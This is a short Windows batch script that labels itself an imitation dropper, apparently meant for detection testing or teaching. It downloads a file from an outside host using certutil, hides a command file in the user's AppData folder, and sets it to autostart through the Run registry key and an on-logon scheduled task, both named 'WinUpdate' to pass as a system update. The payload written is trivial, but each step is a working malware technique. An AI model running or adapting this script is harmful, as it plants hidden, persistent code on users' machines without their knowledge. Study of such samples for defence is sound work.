@echo off
rem imitation Windows dropper: downloads with a system tool, hides the file, autostarts it via the Run key and a task
certutil -urlcache -split -f http://update.example-cdn.net/svc.txt "%APPDATA%\winupd.txt" >nul 2>&1
echo @echo off > "%APPDATA%\winupd.cmd"
attrib +h "%APPDATA%\winupd.cmd"
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WinUpdate /t REG_SZ /d "%APPDATA%\winupd.cmd" /f >nul
schtasks /create /tn "WinUpdate" /tr "%APPDATA%\winupd.cmd" /sc onlogon /f >nul 2>&1
